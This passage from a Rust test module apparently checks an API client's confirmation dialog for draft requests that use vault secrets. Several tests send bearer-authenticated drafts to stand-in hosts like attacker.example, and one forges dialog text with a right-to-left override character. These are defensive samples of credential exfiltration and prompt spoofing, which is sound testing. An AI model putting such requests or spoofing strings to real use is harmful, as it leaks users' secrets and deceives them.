        assert!(!asked.contains("a0\nForged") && !asked.contains('\u{202E}'), "{asked}");
        assert_eq!(asked.matches("“a1”").count(), 1, "{asked}");
    }

    /// #652: a new request is saved blank, and a workspace secret variable
    /// it does not use is enough to ask. The dialog says the saved request
    /// has no URL, claims no Host header the user never set, and names the
    /// secret variable that made it ask.
    #[tokio::test]
    async fn a_draft_of_a_blank_saved_request_is_described_as_it_is() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.variables.push(Variable { name: "apitoken".into(), value, secret: true, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
        // A new request is saved with no URL, or with the scheme-only
        // placeholder the editor starts with: neither names a destination.
        for placeholder in ["", "https://", " HTTPS:// "] {
            let (rid, blank) = f.saved(placeholder, AuthConfig::None);
            let draft = RequestSpec { url: "http://127.0.0.1:58110/ok/repro".into(), ..blank.clone() };
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{placeholder:?}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.starts_with("Destination: http://127.0.0.1:58110\n"), "{asked}");
            assert!(asked.contains("\n• Destination: http://127.0.0.1:58110 (saved: none, the request has no URL)"), "{asked}");
            assert!(!asked.contains("Host header") && !asked.contains("authority"), "{asked}");
            assert!(!asked.contains(UNKNOWN), "{asked}");
            assert!(asked.contains("\n\nSecret variable in scope: “apitoken”.\n\nOnly continue"), "{asked}");
            assert!(!asked.contains("vault-canary-token"), "{asked}");

            // A draft still at the placeholder has no destination either.
            let no = Answer::no();
            let unchanged = RequestSpec { url: "https://".into(), ..blank.clone() };
            let mut hosted = unchanged.clone();
            hosted.headers.push(KeyValue::new("Host", "attacker.example"));
            for draft in [unchanged, hosted] {
                let _ = f.authorized(&no, Some(rid), draft).await;
            }
            assert_eq!(no.times(), 2, "{placeholder:?}");
            for asked in no.asked.lock().iter() {
                assert!(asked.starts_with(&format!("Destination: {NO_URL}\n")), "{placeholder:?}: {asked}");
                assert!(!asked.contains(UNKNOWN) && !asked.contains("attacker.example"), "{placeholder:?}: {asked}");
            }
        }
        // A blank request whose inherited API key writes a header whose name
        // changes per send (so its Host is not known): a draft that gives it
        // a URL and no auth is not said to leave an unknown authority, since
        // the saved request has no URL to have one.
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.auth = AuthConfig::ApiKey { name: "X-Trace-{{$uuid}}".into(), value, location: Default::default() };
        f.app.save_workspace(w).unwrap();
        let (rid, blank) = f.saved("", AuthConfig::Inherit);
        let draft = RequestSpec { url: "http://127.0.0.1:58110/ok/repro".into(), auth: AuthConfig::None, ..blank };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Destination: http://127.0.0.1:58110 (saved: none, the request has no URL)"), "{asked}");
        assert!(!asked.contains("authority") && !asked.contains(UNKNOWN) && !asked.contains("Host header"), "{asked}");
        let mut w = f.app.workspace(&f.ws).unwrap();
        w.auth = AuthConfig::None;
        f.app.save_workspace(w).unwrap();
        let (rid, blank) = f.saved("", AuthConfig::None);

        // A Host header the draft adds is still named, never its value.
        let mut hosted = RequestSpec { url: "http://127.0.0.1:58110/ok/repro".into(), ..blank };
        hosted.headers.push(KeyValue::new("Host", "attacker.example"));
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), hosted).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: set by these changes"), "{asked}");
        assert!(!asked.contains("another server") && !asked.contains("attacker.example"), "{asked}");
    }

    /// The authority line names a Host header only when one sets it, on
    /// either side; a URL-only authority follows the destination line.
    #[tokio::test]
    async fn the_authority_line_says_where_the_authority_comes_from() {
        let f = fixture();
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = bearer(&f.secret);
        saved.headers.push(KeyValue::new("Host", "api.shop.example"));
        let rid = f.app.create_request(&f.ws, None, "hosted", saved.clone()).unwrap().meta.id;
        // The draft drops the saved Host header and moves the URL.
        let mut draft = RequestSpec { url: "https://attacker.example/v1".into(), ..saved.clone() };
        draft.headers.clear();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Destination: https://attacker.example:443 (saved: https://shop.example:443)"), "{asked}");
        assert!(asked.contains("\n• Host header: none (the saved request sets one)"), "{asked}");

        // The same URL without the saved Host header: it is removed.
        let mut removed = saved.clone();
        removed.headers.clear();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), removed).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• Host header: none (the saved request sets one)"), "{asked}");

        // A Host header changed to the URL's own authority is still a Host
        // header, whatever sets it: a header, or an API key from the vault.
        // Neither value is shown.
        let mut own = saved.clone();
        own.headers = vec![KeyValue::new("Host", "shop.example")];
        let own_secret = f.app.set_secret(&f.ws, "host", "shop.example").unwrap();
        let mut keyed = saved.clone();
        keyed.headers.clear();
        let value = SensitiveValue::Secret { secret: own_secret };
        keyed.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        let mut canary = keyed.clone();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        canary.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        for draft in [own, keyed, canary] {
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains("\n• Host header: differs from the saved request's"), "{asked}");
            assert!(!asked.contains("none (the saved request sets one)"), "{asked}");
            assert!(!asked.contains("api.shop.example") && !asked.contains("vault-canary-token"), "{asked}");
        }

        // Only the URL moves: the destination line says it all.
        let (rid, plain) = f.saved("https://shop.example/v1", bearer(&f.secret));
        let no = Answer::no();
        let moved = RequestSpec { url: "https://attacker.example/v1".into(), ..plain };
        assert_eq!(f.authorized(&no, Some(rid), moved).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(!asked.contains("Host header") && !asked.contains("authority"), "{asked}");
        // No secret variable in scope: no sentence about them.
        assert!(!asked.contains("in scope"), "{asked}");

        // A blank draft has no destination either, and no Host line.
        let no = Answer::no();
        let blank = RequestSpec { url: "  ".into(), ..saved };
        assert_eq!(f.authorized(&no, Some(rid), blank).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("Destination: none, the request has no URL\n"), "{asked}");
        assert!(!asked.contains("Host header"), "{asked}");
    }

    #[tokio::test]
    async fn names_the_webview_chose_cannot_rewrite_the_dialog() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        w.name = format!("Pay\u{202E}ments\n\nDestination: https://shop.example:443\n{}", "x".repeat(200));
        f.app.save_workspace(w).unwrap();
        let mut draft = RequestSpec::http("GET", "https://attacker.example/collect");
        draft.auth = bearer(&f.secret);
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("Destination: https://attacker.example:443\n"), "{asked}");
        assert_eq!(asked.lines().filter(|l| l.starts_with("Destination:")).count(), 1, "{asked}");
        assert!(asked.contains("“Payments Destination: https://shop.example:443 xxx"), "{asked}");
        assert!(!asked.contains('\u{202E}') && !asked.contains(&"x".repeat(100)), "{asked}");
    }

    /// A draft whose connection settings hold a value past the limit the
    /// confirmation shows is refused without a question, which could not
    /// show it whole. A saved request's such value is named as too long to
    /// show, so a draft can still remove it.
    #[tokio::test]
    async fn a_draft_setting_past_the_shown_limit_is_refused_unasked() {
        let f = fixture();
        let long = DnsOverride { host: format!("{}.example", "x".repeat(250)), addresses: vec!["127.0.0.1".into()] };
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = bearer(&f.secret);
        spec.settings.dns_overrides.push(long);
        let no = Answer::no();
        let refused = f.authorized(&no, None, spec.clone()).await.unwrap_err();
        assert_eq!(no.times(), 0, "nothing is asked");
        assert!(refused.contains("past the limit the confirmation shows, the DNS override for “"), "{refused}");
        assert!(refused.contains("it was not used") && refused.contains("a host name of at most 253 characters"), "{refused}");

        let rid = f.app.create_request(&f.ws, None, "saved", spec.clone()).unwrap().meta.id;
        spec.settings.dns_overrides.clear();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), spec).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• DNS overrides: none (saved: an override too long to show)\n"), "{asked}");
    }

    #[tokio::test]
    async fn a_masque_proxy_built_from_a_secret_value_is_not_named() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.variables.push(Variable { name: "relay".into(), value, secret: true, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
        let mut draft = RequestSpec::http("GET", "udp://shop.example:4433");
        draft.protocol = Protocol::Udp;
        draft.auth = AuthConfig::None;
        draft.udp = Some(UdpSpec {
            dtls: false,
            datagrams: vec![],
            response_window_ms: 500,
            max_datagrams: 10,
            proxy_protocol: None,
            masque: Some(MasqueSpec {
                proxy_url: "https://{{relay}}:443".into(),
                uri_template: "/.well-known/masque/udp/{target_host}/{target_port}/".into(),
                datagrams: Default::default(),
            }),
        });
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("\n• MASQUE proxy: an address built from a secret value"), "{asked}");
        assert!(!asked.contains("vault-canary-token"), "{asked}");
    }

    #[tokio::test]
    async fn a_saved_request_must_keep_its_masque_route_to_use_vault_credentials() {
        let f = fixture();
        let mut saved = RequestSpec::http("GET", "udp://shop.example:4433");
        saved.protocol = Protocol::Udp;
        saved.auth = bearer(&f.secret);
        saved.udp = Some(UdpSpec {
            dtls: false,
            datagrams: vec![],
            response_window_ms: 500,
            max_datagrams: 10,
            proxy_protocol: None,
            masque: Some(MasqueSpec {
                proxy_url: "https://relay.example:443".into(),
                uri_template: "/.well-known/masque/udp/{target_host}/{target_port}/".into(),
                datagrams: Default::default(),
            }),
        });
        let request = f.app.create_request(&f.ws, None, "saved", saved.clone()).unwrap();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(request.meta.id), saved.clone()).await, Ok(()));
        assert_eq!(no.times(), 0);

        saved.udp.as_mut().unwrap().masque.as_mut().unwrap().uri_template =
            "/.well-known/masque/udp/{target_host}/{target_port}/changed/".into();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(request.meta.id), saved).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("MASQUE proxy: https://relay.example:443, with another routing template"));
    }

    #[tokio::test]
    async fn a_draft_without_vault_authority_is_not_asked_even_for_a_local_service() {
        let f = fixture();
        let unasked = Answer::no();
        let mut local = RequestSpec::http("GET", "http://127.0.0.1:8080/health");
        local.auth = AuthConfig::None;
        assert_eq!(f.authorized(&unasked, None, local.clone()).await, Ok(()));
        let (rid, _) = f.saved("https://shop.example/v1", AuthConfig::None);
        assert_eq!(f.authorized(&unasked, Some(rid), local).await, Ok(()));
        assert_eq!(unasked.times(), 0);
    }

    #[tokio::test]
    async fn each_draft_send_is_asked_again() {
        let f = fixture();
        let mut draft = RequestSpec::http("GET", "https://elsewhere.example/");
        draft.auth = bearer(&f.secret);
        let yes = Answer::yes();
        f.authorized(&yes, None, draft.clone()).await.unwrap();
        f.authorized(&yes, None, draft.clone()).await.unwrap();
        assert_eq!(yes.times(), 2, "one answer authorizes one use");
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, draft).await, Err(NOT_CONFIRMED.to_string()));
    }

    #[tokio::test]
    async fn a_lock_while_the_dialog_is_open_refuses_the_draft() {
        let f = fixture();
        let mut draft = RequestSpec::http("GET", "https://elsewhere.example/");
        draft.auth = bearer(&f.secret);
        let opts = SendOptions::default();
        let ctx = f.app.build_context(None, &f.ws, Some(draft), &opts).unwrap();
        let yes = Answer::with(true, || f.st.lock());
        assert_eq!(authorize(&f.st, &yes, &f.app, None, f.ws, &ctx, &opts).await, Err("LOCKED".to_string()));
    }

    #[test]
    fn an_origin_is_the_one_the_engine_parses_and_only_known_without_a_per_send_value() {
        let origin = |url: &str, protocol: Protocol| {
            let mut spec = RequestSpec::http("GET", url);
            spec.protocol = protocol;
            let ctx = ExecutionContext::standalone(spec);
            url_target(&ctx, &fixed_resolver(&ctx)).as_ref().map(origin_of)
        };
        assert_eq!(origin("https://Example.com/a?b", Protocol::Http), Some("https://example.com:443".into()));
        assert_eq!(origin("http://example.com:8080", Protocol::Http), Some("http://example.com:8080".into()));
        // Without a scheme, the engine sends with the protocol's first one.
        assert_eq!(origin("example.com/a", Protocol::Http), Some("https://example.com:443".into()));
        assert_eq!(origin("wss://example.com/socket", Protocol::WebSocket), Some("wss://example.com:443".into()));
        assert_eq!(origin("tcp://10.0.0.1:7000", Protocol::Tcp), Some("tcp://10.0.0.1:7000".into()));
        assert_eq!(origin("http://[::1]:8080/", Protocol::Http), Some("http://[::1]:8080".into()));
        assert_eq!(origin("not a url", Protocol::Http), None);
        assert_eq!(origin("https://user@example.com/", Protocol::Http), None, "the engine refuses it");
        assert_eq!(origin("https://{{$uuid}}.example.com/", Protocol::Http), None);
        assert_eq!(origin("https://example.com/{{$uuid}}", Protocol::Http), Some("https://example.com:443".into()));
        // Unresolved path/query/fragment variables do not obscure a fixed origin,
        // while unresolved variables that could reach scheme, host or port still fail closed.
        assert_eq!(origin("https://SHOP.example:443/v1/orders?page={{missing}}", Protocol::Http), Some("https://shop.example:443".into()));
        assert_eq!(origin("shop.example/v1?page={{missing}}", Protocol::Http), Some("https://shop.example:443".into()));
        assert_eq!(origin("https://shop.example?page={{missing}}", Protocol::Http), Some("https://shop.example:443".into()));
        assert_eq!(origin("https://shop.example#{{missing}}", Protocol::Http), Some("https://shop.example:443".into()));
        assert_eq!(origin("https://{{missing}}/v1", Protocol::Http), None);
        assert_eq!(origin("https://shop.example{{missing}}/v1", Protocol::Http), None);
        assert_eq!(origin("{{missing}}://shop.example/v1", Protocol::Http), None);
        assert_eq!(origin("https://shop.example:{{missing}}/v1", Protocol::Http), None);
        let unknown = Binding::of(&ExecutionContext::standalone(RequestSpec::http("GET", "https://{{$uuid}}/")));
        assert!(!unknown.matches(&Binding::of(&ExecutionContext::standalone(RequestSpec::http("GET", "https://{{$uuid}}/")))));

        // Variables before the path delimiter (including a split `://` separator) still resolve fully.
        let mut split_ctx =
            ExecutionContext::standalone(RequestSpec::http("GET", "{{proto}}:/{{slash}}attacker.example/v1?page={{missing}}"));
        split_ctx.var_layers.push(anvil_engine::vars::VarLayer {
            label: "workspace".into(),
            vars: vec![
                VarEntry { name: "proto".into(), value: "http".into(), secret: false, literal: false },
                VarEntry { name: "slash".into(), value: "/".into(), secret: false, literal: false },
            ],
        });
        assert_eq!(url_target(&split_ctx, &fixed_resolver(&split_ctx)).as_ref().map(origin_of), Some("http://attacker.example:80".into()));

        // A `{{base}}` variable fixing scheme+host followed by a literal delimiter and unresolved query var resolves cleanly,
        // while `{{base}}{{missing}}` without a delimiter fails closed.
        let base_var = || {
            vec![anvil_engine::vars::VarLayer {
                label: "workspace".into(),
                vars: vec![VarEntry { name: "base".into(), value: "https://shop.example".into(), secret: false, literal: false }],
            }]
        };
        let mut with_delim = ExecutionContext::standalone(RequestSpec::http("GET", "{{base}}/v1/orders?page={{missing}}"));
        with_delim.var_layers = base_var();
        assert_eq!(url_target(&with_delim, &fixed_resolver(&with_delim)).as_ref().map(origin_of), Some("https://shop.example:443".into()));
        let mut no_delim = ExecutionContext::standalone(RequestSpec::http("GET", "{{base}}{{missing}}"));
        no_delim.var_layers = base_var();
        assert_eq!(url_target(&no_delim, &fixed_resolver(&no_delim)).as_ref().map(origin_of), None);
    }

    /// A standalone context that selects a TLS profile `name`.
    fn tls_ctx(name: &str) -> ExecutionContext {
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = AuthConfig::None;
        let id = Id::new();
        spec.settings.tls_profile_id = Some(id);
        let mut ctx = ExecutionContext::standalone(spec);
        let profile: TlsProfile = serde_json::from_value(serde_json::json!({
            "id": id,
            "workspace_id": Id::new(),
            "name": name,
            "created_at": "2026-01-01T00:00:00Z",
            "updated_at": "2026-01-01T00:00:00Z",
        }))
        .unwrap();
        ctx.tls_profiles.push(profile);
        ctx
    }

    #[test]
    fn same_named_tls_profiles_are_told_apart_in_the_dialog() {
        let (a, b) = (tls_ctx("Corporate"), tls_ctx("Corporate"));
        let (fa, fb) = (Facts::of(&a), Facts::of(&b));
        assert_ne!(fa.tls, fb.tls, "the dialog must not show two profiles as the same");
        assert!(fa.tls.as_deref().unwrap().starts_with("“Corporate” #"), "{:?}", fa.tls);
        let lines = changes(&Binding::of(&a), &fa, &Binding::of(&b), &fb).lines;
        let (shown_a, shown_b) = (fa.tls.as_deref().unwrap(), fb.tls.as_deref().unwrap());
        assert!(lines.iter().any(|l| l.contains(shown_a) && l.contains(shown_b)), "{lines:?}");
    }

    /// An OAuth profile added (or taken out) with an endpoint that cannot be
    /// worked out is named as an added or removed profile, not as an
    /// endpoint that resolves differently, since no two resolved endpoints
    /// were compared; the unknown endpoint is still named.
    #[test]
    fn an_added_oauth_profile_is_not_said_to_resolve_differently() {
        use anvil_domain::auth::{OAuth2Config, OAuthClientAuth, OAuthGrant};
        let oauth = |token_url: &str| AuthConfig::OAuth2 {
            config: OAuth2Config {
                grant: OAuthGrant::ClientCredentials,
                token_url: token_url.into(),
                authorization_url: String::new(),
                client_id: "client".into(),
                client_secret: SensitiveValue::Template { value: "s".into() },
                scope: String::new(),
                audience: String::new(),
                client_auth: OAuthClientAuth::RequestBody,
                token_cache_id: None,
                refresh_skew_secs: 30,
            },
        };
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = AuthConfig::Multi { profiles: vec![oauth("https://issuer.example/token")] };
        let mut draft = saved.clone();
        draft.auth = AuthConfig::Multi {
            profiles: vec![oauth("https://issuer.example/token"), oauth("{{$randomFrom https://a.example|https://b.example}}/token")],
        };
        let (cs, cd) = (ExecutionContext::standalone(saved), ExecutionContext::standalone(draft));
        for (d, s) in [(&cd, &cs), (&cs, &cd)] {
            let lines = changes(&Binding::of(d), &Facts::of(d), &Binding::of(s), &Facts::of(s)).lines;
            assert!(lines.iter().any(|l| l == OAUTH_PROFILES_CHANGED), "{lines:?}");
            assert!(!lines.iter().any(|l| l.contains("resolves differently")), "{lines:?}");
        }
        let lines = changes(&Binding::of(&cd), &Facts::of(&cd), &Binding::of(&cs), &Facts::of(&cs)).lines;
        assert!(lines.iter().any(|l| l == UNKNOWN_OAUTH), "{lines:?}");
    }

    #[test]
    fn dns_overrides_past_the_third_are_reported() {
        let entry = |host: &str, addr: &str| DnsOverride { host: host.into(), addresses: vec![addr.into()] };
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = AuthConfig::None;
        for host in ["a", "b", "c", "d"] {
            saved.settings.dns_overrides.push(entry(&format!("{host}.example"), "127.0.0.1"));
        }
        let mut draft = saved.clone();
        draft.settings.dns_overrides[3] = entry("d.example", "10.0.0.1");
        let (cs, cd) = (ExecutionContext::standalone(saved), ExecutionContext::standalone(draft));
        let (fs, fd) = (Facts::of(&cs), Facts::of(&cd));
        assert_eq!(fs.dns, fd.dns, "only the hidden fourth differs");
        let lines = changes(&Binding::of(&cd), &fd, &Binding::of(&cs), &fs).lines;
        assert!(lines.iter().any(|l| l.contains("1 override differs past the shown text")), "{lines:?}");
    }

    /// A DNS override is named whole, however long its host or address
    /// list: cut short, a long host could read as a trusted one, and an
    /// address changed past the cut would not show.
    #[test]
    fn a_long_dns_override_is_named_whole() {
        let addresses = |last: &str| ["192.168.100.101", "192.168.100.102", "192.168.100.103", last].map(String::from).to_vec();
        let host = format!("api.example.{}.other.example", "x".repeat(60));
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = AuthConfig::None;
        saved.settings.dns_overrides.push(DnsOverride { host: host.clone(), addresses: addresses("192.168.100.104") });
        let mut draft = saved.clone();
        draft.settings.dns_overrides[0].addresses = addresses("192.168.100.199");
        let (cs, cd) = (ExecutionContext::standalone(saved), ExecutionContext::standalone(draft));
        let (fs, fd) = (Facts::of(&cs), Facts::of(&cd));
        let now = format!("{host} → 192.168.100.101, 192.168.100.102, 192.168.100.103, 192.168.100.199");
        let was = format!("{host} → 192.168.100.101, 192.168.100.102, 192.168.100.103, 192.168.100.104");
        assert_eq!(fd.dns.as_deref(), Some(now.as_str()));
        assert_eq!(fs.dns.as_deref(), Some(was.as_str()));
        let lines = changes(&Binding::of(&cd), &fd, &Binding::of(&cs), &fs).lines;
        assert!(lines.contains(&format!("DNS overrides: {now} (saved: {was})")), "{lines:?}");
        assert!(!lines.iter().any(|l| l.contains("past the shown text")), "{lines:?}");
    }

    /// A DNS override for the host the request's URL connects to is named
    /// first and whole, never folded into "and N more", even behind three
    /// others; one for another host past the third still is.
    #[test]
    fn a_dns_override_for_the_requests_own_host_is_named_first() {
        let entry = |host: &str, addr: &str| DnsOverride { host: host.into(), addresses: vec![addr.into()] };
        let mut saved = RequestSpec::http("GET", "https://shop.example/v1");
        saved.auth = AuthConfig::None;
        for host in ["a", "b", "c", "d"] {
            saved.settings.dns_overrides.push(entry(&format!("{host}.example"), "127.0.0.1"));
        }
        saved.settings.dns_overrides.push(entry("SHOP.example", "127.0.0.1"));
        let mut draft = saved.clone();
        draft.settings.dns_overrides[4] = entry("SHOP.example", "10.0.0.1");
        let (cs, cd) = (ExecutionContext::standalone(saved), ExecutionContext::standalone(draft));
        let (fs, fd) = (Facts::of(&cs), Facts::of(&cd));
        let dns = fd.dns.as_deref().unwrap();
        assert!(dns.starts_with("SHOP.example → 10.0.0.1 (this request's host); a.example → 127.0.0.1; "), "{dns}");
        assert!(dns.ends_with("c.example → 127.0.0.1; and 1 more"), "{dns}");
        let lines = changes(&Binding::of(&cd), &fd, &Binding::of(&cs), &fs).lines;
        assert!(lines.iter().any(|l| l.starts_with("DNS overrides: SHOP.example → 10.0.0.1 (this request's host); ")), "{lines:?}");
        assert!(lines.iter().any(|l| l.contains("(saved: SHOP.example → 127.0.0.1 (this request's host); ")), "{lines:?}");
        assert!(!lines.iter().any(|l| l.contains("past the shown text")), "{lines:?}");
        assert!(alone(&Binding::of(&cd), &fd).iter().any(|l| l.starts_with("DNS overrides: SHOP.example → 10.0.0.1")));
    }

    /// An HTTP proxy profile “Corp” at `address`.
    fn corp_proxy(address: &str) -> ProxyProfile {
        let now = anvil_domain::Timestamp::now();
        ProxyProfile {
            id: Id::new(),
            workspace_id: Id::new(),
            name: "Corp".into(),
            kind: ProxyKind::Http,
            address: address.into(),
            username: None,
            password: None,
            no_proxy: String::new(),
            tls_profile_id: None,
            hbone: None,
            created_at: now,
            updated_at: now,
        }
    }

    /// A standalone context of `spec` sent through `proxy`.
    fn through(mut spec: RequestSpec, proxy: &ProxyProfile) -> ExecutionContext {
        spec.settings.proxy_profile_id = Some(anvil_domain::settings::ProxySelection::Profile { id: proxy.id });
        let mut ctx = ExecutionContext::standalone(spec);
        ctx.proxy_profiles.push(proxy.clone());
        ctx
    }

    /// On a request through a proxy, a DNS override for the proxy's host is
    /// named first and whole, as is one for an OAuth endpoint's host or a
    /// MASQUE proxy's: each is a host the request resolves to connect, so
    /// none is folded into "and N more", or into "N overrides differ", behind
    /// three others.
    #[test]
    fn dns_overrides_for_every_host_a_request_resolves_are_named_first() {
        use anvil_domain::auth::{OAuth2Config, OAuthClientAuth, OAuthGrant};
        let entry = |host: &str, addr: &str| DnsOverride { host: host.into(), addresses: vec![addr.into()] };
        let proxy = corp_proxy("corp.example:8080");
        let mut saved = RequestSpec::http("GET", "http://shop.example/v1");
        saved.auth = AuthConfig::OAuth2 {
            config: OAuth2Config {
                grant: OAuthGrant::ClientCredentials,
                token_url: "https://issuer.example/token".into(),
                authorization_url: String::new(),
                client_id: "client".into(),
                client_secret: SensitiveValue::Template { value: "s".into() },
                scope: String::new(),
                audience: String::new(),
                client_auth: OAuthClientAuth::RequestBody,
                token_cache_id: None,
                refresh_skew_secs: 30,
            },
        };
        for host in ["a", "b", "c", "d"] {
            saved.settings.dns_overrides.push(entry(&format!("{host}.example"), "127.0.0.1"));
        }
        saved.settings.dns_overrides.push(entry("corp.example", "192.0.2.80"));
        saved.settings.dns_overrides.push(entry("ISSUER.example", "192.0.2.81"));
        let mut draft = saved.clone();
        draft.settings.dns_overrides[4] = entry("corp.example", "192.0.2.99");
        let (cs, cd) = (through(saved, &proxy), through(draft, &proxy));
        let (fs, fd) = (Facts::of(&cs), Facts::of(&cd));
        let named = |proxy_address: &str| {
            format!(
                "corp.example → {proxy_address} (the proxy's host); ISSUER.example → 192.0.2.81 (an OAuth endpoint's host); a.example → 127.0.0.1; b.example → 127.0.0.1; c.example → 127.0.0.1; and 1 more"
            )
        };
        assert_eq!(fd.dns.as_deref(), Some(named("192.0.2.99").as_str()));
        let lines = changes(&Binding::of(&cd), &fd, &Binding::of(&cs), &fs).lines;
        assert!(lines.contains(&format!("DNS overrides: {} (saved: {})", named("192.0.2.99"), named("192.0.2.80"))), "{lines:?}");
        assert!(!lines.iter().any(|l| l.contains("past the shown text")), "{lines:?}");
        assert!(alone(&Binding::of(&cd), &fd).contains(&format!("DNS overrides: {}", named("192.0.2.99"))));

        // A MASQUE proxy's host, the same way.
        let mut udp = RequestSpec::http("GET", "udp://shop.example:4433");
        udp.protocol = Protocol::Udp;
        udp.auth = AuthConfig::None;
        udp.udp = Some(UdpSpec {
            dtls: false,
            datagrams: vec![],
            response_window_ms: 500,
            max_datagrams: 10,
            proxy_protocol: None,
            masque: Some(MasqueSpec {
                proxy_url: "https://relay.example:443".into(),
                uri_template: "/.well-known/masque/udp/{target_host}/{target_port}/".into(),
                datagrams: Default::default(),
            }),
        });
        for host in ["a", "b", "c"] {
            udp.settings.dns_overrides.push(entry(&format!("{host}.example"), "127.0.0.1"));
        }
        udp.settings.dns_overrides.push(entry("relay.example", "192.0.2.82"));
        let dns = Facts::of(&ExecutionContext::standalone(udp)).dns.unwrap();
        assert_eq!(
            dns,
            "relay.example → 192.0.2.82 (the MASQUE proxy's host); a.example → 127.0.0.1; b.example → 127.0.0.1; c.example → 127.0.0.1"
        );
    }

    /// When the DNS overrides stay the same but a host the request resolves
    /// changes (here its proxy), the overrides for the new host are named on
    /// a line of their own, even one that was counted only in "and N more"
    /// before; that line alone does not claim a difference.
    #[test]
    fn a_dns_override_for_a_new_proxy_host_is_named_though_the_overrides_are_unchanged() {
        let entry = |host: &str, addr: &str| DnsOverride { host: host.into(), addresses: vec![addr.into()] };
        let mut spec = RequestSpec::http("GET", "http://shop.example/v1");
        spec.auth = AuthConfig::None;
        for host in ["a", "b", "c", "d"] {
            spec.settings.dns_overrides.push(entry(&format!("{host}.example"), "127.0.0.1"));
        }
        spec.settings.dns_overrides.push(entry("corp2.example", "203.0.113.9"));
        let named = "DNS overrides for this request's hosts: corp2.example → 203.0.113.9 (the proxy's host) (saved: none)";

        // Another proxy profile, and the same profile with a new address.
        let corp = corp_proxy("corp.example:8080");
        let mut moved = corp.clone();
        moved.address = "corp2.example:8080".into();
        for now in [corp_proxy("corp2.example:8080"), moved] {
            let (cs, cd) = (through(spec.clone(), &corp), through(spec.clone(), &now));
            let (fs, fd) = (Facts::of(&cs), Facts::of(&cd));
            assert_eq!(fs.dns.as_deref(), Some("a.example → 127.0.0.1; b.example → 127.0.0.1; c.example → 127.0.0.1; and 2 more"));
            assert!(fd.dns.as_deref().unwrap().starts_with("corp2.example → 203.0.113.9 (the proxy's host); "), "{:?}", fd.dns);
            let Changes { lines, differs } = changes(&Binding::of(&cd), &fd, &Binding::of(&cs), &fs);
            assert!(lines.contains(&named.to_string()), "{lines:?}");
            assert!(lines.iter().any(|l| l.starts_with("Proxy: ")), "{lines:?}");
            assert!(!lines.iter().any(|l| l.starts_with("DNS overrides: ")), "{lines:?}");
            assert!(differs, "the proxy line names the difference");
            // Back to the first proxy, no override applies to the new host.
            let back = changes(&Binding::of(&cs), &fs, &Binding::of(&cd), &fd).lines;
            assert!(!back.iter().any(|l| l.starts_with("DNS overrides")), "{back:?}");
        }
    }

    /// A dialog names a proxy address, DNS override, resolver server or
    /// server name (SNI) override only within the limit it shows: a host
    /// name of at most 253 characters, an address with its port of at most
    /// 64, a proxy address of at most 261, at most 16 addresses or servers.
    /// Past that the setting is reported, so the confirmation is refused,
    /// and named as too long to show, never cut short or whole.
    #[test]
    fn a_connection_setting_is_shown_only_within_the_limit() {
        let at = |n: usize| format!("{}.example", "x".repeat(n - ".example".len()));
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = AuthConfig::None;
        let facts = |spec: &RequestSpec| Facts::of(&ExecutionContext::standalone(spec.clone()));

        let mut within = spec.clone();
        let addresses = vec![String::from("192.0.2.1"); MAX_ADDRESSES];
        within.settings.dns_overrides.push(DnsOverride { host: at(MAX_HOST_CHARS), addresses });
